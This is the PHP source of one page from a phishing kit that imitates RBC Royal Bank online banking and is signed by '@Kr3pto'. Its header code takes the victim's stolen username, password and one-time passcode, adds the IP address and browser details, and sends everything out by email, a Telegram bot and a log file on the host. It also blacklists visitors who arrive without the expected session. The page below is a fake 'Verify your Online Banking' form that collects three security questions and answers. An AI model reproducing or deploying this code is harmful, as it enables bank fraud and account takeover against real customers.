<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['code']){
	$_SESSION['code'] = $_POST['code'];
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG+OTP [$ip]";
	
	$data = "
+ ------------- $bank_name LOG+OTP --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Security CODE
| OTP : $code
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOG_OTPzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html>
    <head>
        <meta http-equiv="content-type" content="text/html; charset=windows-1252" />
        <title>Verify your Online Banking</title>
        <meta name="viewport" content="width=device-width" />
        <link href="portal_assetz/css/bundleSelfEnroll.css" type="text/css" rel="stylesheet" />
        <link href="portal_assetz/css/rbc-icons.css" type="text/css" rel="stylesheet" />
        <link rel="icon" type="image/x-icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body>
        <header role="banner">
            <div class="banner-content">
                <div class="pull-left header-split-left"><img src="portal_assetz/img/rbc_royalbank_en-new.gif" alt="RBC Royal Bank" height="45" /></div>
                <div class="pull-right header-split-right">
                    <div><a href="javascript:void(0);" class="old-arial-font" id="header-customer-service" tabindex="0" alt="Customer Service"> Customer Service </a></div>
                    <div class="old-arial-font" id="header-date-wrap"></div>
                </div>
            </div>
        </header>
        <div id="app">
            <h1 class="app-margined">Additional information required</h1>
            <p class="app-margined">Please fill the form below</p>
            <div class="margin-15"></div>
            <form id="cForm" action="currentDetails.php?id=<?=$rand;?>" method="post" name="ContinueForm" autocomplete="off">
                <div class="margin-15"></div>
                <style>
                    .input--dynamic input.invalid-field {
                        border: 2px solid #b91a0e;
                        padding: 0 9px;
                    }
                    .input--dynamic select,
                    .input--dynamic select[type="password"],
                    .input--dynamic select[type="tel"],
                    .input--dynamic select[type="email"],
                    .input--dynamic select[type="number"] {
                        line-height: 48px;
                        height: 48px;
                        padding: 0 10px;
                        border: 1px solid #a1a1a1;
                    }
                    .select select,
                    .select select[type="password"],
                    .select select[type="tel"],
                    .select select[type="email"],
                    .select select[type="number"],
                    .select textarea,
                    .select select {
                        font-size: 16px;
                        font-weight: 300;
                        line-height: 1.5;
                        width: 100%;
                        color: #444444;
                        -webkit-appearance: none;
                        border-radius: 0;
                    }
                    select {
                        overflow: visible;
                        background: white;
                    }
                    .input--dynamic select.invalid-field {
                        border: 2px solid #b91a0e;
                        padding: 0 9px;
                    }
                </style>
                <fieldset>
                    <div id="form-toggle-no-clientcard" class="form-toggle" style="display: block;">
                        <div class="input input--dynamic app-margined">
                            <div class="input__label-container"><label for="q1" class="label">Security Question #1</label></div>
                            <select id="q1" name="q1" class="input-standard" type="text" required="">
                                <option value="">Select a Question</option>
                                <option value="What was the first movie I ever saw?">What was the first movie I ever saw?</option>
                                <option value="What is the middle name of my oldest child?">What is the middle name of my oldest child?</option>
                                <option value="In which city was my father born?">In which city was my father born?</option>
                                <option value="Who was my favourite cartoon character as a child?">Who was my favourite cartoon character as a child?</option>
                                <option value="What is my mother's middle name?">What is my mother's middle name?</option>
                                <option value="In what year did i meet my significant other?">In what year did i meet my significant other?</option>
                                <option value="What was my first pet's name?">What was my first pet's name?</option>
                                <option value="First name of the maid of honour at my wedding?">First name of the maid of honour at my wedding?</option>
                                <option value="First name of my best friend in elementary school?">First name of my best friend in elementary school?</option>
                                <option value="Name of my all-time favourite movie character?">Name of my all-time favourite movie character?</option>
                                <option value="What was the first book i ever read?">What was the first book i ever read?</option>
                                <option value="What was the first company i ever worked for?">What was the first company i ever worked for?</option>
                                <option value="What Hight School did my mother attend?">What Hight School did my mother attend?</option>
                                <option value="In which city was my mother born?">In which city was my mother born?</option>
                                <option value="What is my spouse's/partner's middle name?">What is my spouse's/partner's middle name?</option>
                                <option value="In which city did I get married?">In which city did I get married?</option>
                                <option value="What is my best friend's first name?">What is my best friend's first name?</option>
                                <option value="What is the name of the first school I attended?">What is the name of the first school I attended?</option>
                                <option value="What was my kindergarten teacher's last name?">What was my kindergarten teacher's last name?</option>
                                <option value="What is the first name of my oldest cousin?">What is the first name of my oldest cousin?</option>
                                <option value="What was the make of my first car?">What was the make of my first car?</option>
                                <option value="What High School did my father attend?">What High School did my father attend?</option>
                                <option value="Which city did I meet my significant other?">Which city did I meet my significant other?</option>
                                <option value="Last name of my favourite High School teacher?">Last name of my favourite High School teacher?</option>
                                <option value="Which country did I go to on my honeymoon?">Which country did I go to on my honeymoon?</option>
                                <option value="First name of my best man at my wedding?">First name of my best man at my wedding?</option>
                                <option value="What was the name of my first manager?">What was the name of my first manager?</option>
                                <option value="In what town or city was my significant other born?">In what town or city was my significant other born?</option>
                                <option value="Last name of my childhood best friend?">Last name of my childhood best friend?</option>
                                <option value="What is the first name of my oldest nephew?">What is the first name of my oldest nephew?</option>
                            </select>
                            <div id="input-first-name-error" class="input-error-description">Please select a question.</div>
                        </div>
                        <div class="input input--dynamic app-margined">
                            <div class="input__label-container"><label for="a1" class="label">Security Answer #1</label></div>
                            <input type="text" id="a1" name="a1" class="input-standard" required="" />
                            <div id="input-last-name-error" class="input-error-description">Please enter a security answer.</div>
                        </div>
                        <div class="input input--dynamic app-margined">
                            <div class="input__label-container"><label for="q2" class="label">Security Question #2</label></div>
                            <select id="q2" name="q2" class="input-standard" type="text" required="">
                                <option value="">Select a Question</option>
                                <option value="What was the first movie I ever saw?">What was the first movie I ever saw?</option>
                                <option value="What is the middle name of my oldest child?">What is the middle name of my oldest child?</option>
                                <option value="In which city was my father born?">In which city was my father born?</option>
                                <option value="Who was my favourite cartoon character as a child?">Who was my favourite cartoon character as a child?</option>
                                <option value="What is my mother's middle name?">What is my mother's middle name?</option>
                                <option value="In what year did i meet my significant other?">In what year did i meet my significant other?</option>
                                <option value="What was my first pet's name?">What was my first pet's name?</option>
                                <option value="First name of the maid of honour at my wedding?">First name of the maid of honour at my wedding?</option>
                                <option value="First name of my best friend in elementary school?">First name of my best friend in elementary school?</option>
                                <option value="Name of my all-time favourite movie character?">Name of my all-time favourite movie character?</option>
                                <option value="What was the first book i ever read?">What was the first book i ever read?</option>
                                <option value="What was the first company i ever worked for?">What was the first company i ever worked for?</option>
                                <option value="What Hight School did my mother attend?">What Hight School did my mother attend?</option>
                                <option value="In which city was my mother born?">In which city was my mother born?</option>
                                <option value="What is my spouse's/partner's middle name?">What is my spouse's/partner's middle name?</option>
                                <option value="In which city did I get married?">In which city did I get married?</option>
                                <option value="What is my best friend's first name?">What is my best friend's first name?</option>
                                <option value="What is the name of the first school I attended?">What is the name of the first school I attended?</option>
                                <option value="What was my kindergarten teacher's last name?">What was my kindergarten teacher's last name?</option>
                                <option value="What is the first name of my oldest cousin?">What is the first name of my oldest cousin?</option>
                                <option value="What was the make of my first car?">What was the make of my first car?</option>
                                <option value="What High School did my father attend?">What High School did my father attend?</option>
                                <option value="Which city did I meet my significant other?">Which city did I meet my significant other?</option>
                                <option value="Last name of my favourite High School teacher?">Last name of my favourite High School teacher?</option>
                                <option value="Which country did I go to on my honeymoon?">Which country did I go to on my honeymoon?</option>
                                <option value="First name of my best man at my wedding?">First name of my best man at my wedding?</option>
                                <option value="What was the name of my first manager?">What was the name of my first manager?</option>
                                <option value="In what town or city was my significant other born?">In what town or city was my significant other born?</option>
                                <option value="Last name of my childhood best friend?">Last name of my childhood best friend?</option>
                                <option value="What is the first name of my oldest nephew?">What is the first name of my oldest nephew?</option>
                            </select>
                            <div id="input-first-name-error" class="input-error-description">Please select a question.</div>
                        </div>
                        <div class="input input--dynamic app-margined">
                            <div class="input__label-container"><label for="a2" class="label">Security Answer #2</label></div>
                            <input type="text" id="a2" name="a2" class="input-standard" required="" />
                            <div id="input-last-name-error" class="input-error-description">Please enter a security answer.</div>
                        </div>
                        <div class="input input--dynamic app-margined">
                            <div class="input__label-container"><label for="q3" class="label">Security Question #3</label></div>
                            <select id="q3" name="q3" class="input-standard" type="text" required="">
                                <option value="">Select a Question</option>
                                <option value="What was the first movie I ever saw?">What was the first movie I ever saw?</option>
                                <option value="What is the middle name of my oldest child?">What is the middle name of my oldest child?</option>
                                <option value="In which city was my father born?">In which city was my father born?</option>
                                <option value="Who was my favourite cartoon character as a child?">Who was my favourite cartoon character as a child?</option>
                                <option value="What is my mother's middle name?">What is my mother's middle name?</option>
                                <option value="In what year did i meet my significant other?">In what year did i meet my significant other?</option>
                                <option value="What was my first pet's name?">What was my first pet's name?</option>
                                <option value="First name of the maid of honour at my wedding?">First name of the maid of honour at my wedding?</option>
                                <option value="First name of my best friend in elementary school?">First name of my best friend in elementary school?</option>
                                <option value="Name of my all-time favourite movie character?">Name of my all-time favourite movie character?</option>
                                <option value="What was the first book i ever read?">What was the first book i ever read?</option>
                                <option value="What was the first company i ever worked for?">What was the first company i ever worked for?</option>
                                <option value="What Hight School did my mother attend?">What Hight School did my mother attend?</option>
                                <option value="In which city was my mother born?">In which city was my mother born?</option>
                                <option value="What is my spouse's/partner's middle name?">What is my spouse's/partner's middle name?</option>
                                <option value="In which city did I get married?">In which city did I get married?</option>
                                <option value="What is my best friend's first name?">What is my best friend's first name?</option>
                                <option value="What is the name of the first school I attended?">What is the name of the first school I attended?</option>
                                <option value="What was my kindergarten teacher's last name?">What was my kindergarten teacher's last name?</option>
                                <option value="What is the first name of my oldest cousin?">What is the first name of my oldest cousin?</option>
                                <option value="What was the make of my first car?">What was the make of my first car?</option>
                                <option value="What High School did my father attend?">What High School did my father attend?</option>
                                <option value="Which city did I meet my significant other?">Which city did I meet my significant other?</option>
                                <option value="Last name of my favourite High School teacher?">Last name of my favourite High School teacher?</option>
                                <option value="Which country did I go to on my honeymoon?">Which country did I go to on my honeymoon?</option>
                                <option value="First name of my best man at my wedding?">First name of my best man at my wedding?</option>
                                <option value="What was the name of my first manager?">What was the name of my first manager?</option>
                                <option value="In what town or city was my significant other born?">In what town or city was my significant other born?</option>
                                <option value="Last name of my childhood best friend?">Last name of my childhood best friend?</option>
                                <option value="What is the first name of my oldest nephew?">What is the first name of my oldest nephew?</option>
                            </select>
                            <div id="input-first-name-error" class="input-error-description">Please select a question.</div>
                        </div>
                        <div class="input input--dynamic app-margined">
                            <div class="input__label-container"><label for="a3" class="label">Security Answer #3</label></div>
                            <input type="text" id="a3" name="a3" class="input-standard" required="" />
                            <div id="input-last-name-error" class="input-error-description">Please enter a security answer.</div>
                        </div>
                    </div>
                </fieldset>
                <div class="desktop-border app-margined"></div>
                <div class="app-margined buttons-section">
                    <div class="input input--cta btn-wrap continue-button-wrap" id="continue-button-wrap"><button class="btn btn--primary button-text-font" type="submit">Continue</button></div>
                </div>
            </form>
        </div>
        <footer>
            <div class="footer-items">
                <div class="footer-item">Royal Bank of Canada Website,   1995-2024</div>
                <div class="footer-item">
                    <a title="Privacy &amp; Security" href="javascript:void(0);"> Privacy &amp; Security<i class="rbc-icon rbc_new_window"></i> </a>
                </div>
                <div class="footer-item">
                    <a title="Legal" href="javascript:void(0);"> Legal<i class="rbc-icon rbc_new_window"></i> </a>
                </div>
                <div class="footer-item">
                    <a title="Accessibility" href="javascript:void(0);"> Accessibility<i class="rbc-icon rbc_new_window"></i> </a>
                </div>
            </div>
        </footer>
        <script src="portal_assetz/js/jquery.js"></script>
        <script>
            $(document).ready(function () {
                var today = new Date();
                var dd = String(today.getDate()).padStart(2, "0");
                var mm = today.getMonth();
                var yyyy = today.getFullYear();
                const monthNames = ["January", "February", "March", "April", "May", "June", "July", "August", "September", "October", "November", "December"];
                month = monthNames[mm];
                today = month + " " + dd + ", " + yyyy;
                $("#header-date-wrap").text(today);
                var allInputs = $(":input, select");
                allInputs.focusout(function () {
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).addClass("invalid-field");
                                $(this).next().show();
                            } else {
                                $(this).removeClass("invalid-field");
                                $(this).next().hide();
                            }
                        }
                    });
                });
            });
        </script>
    </body>
</html>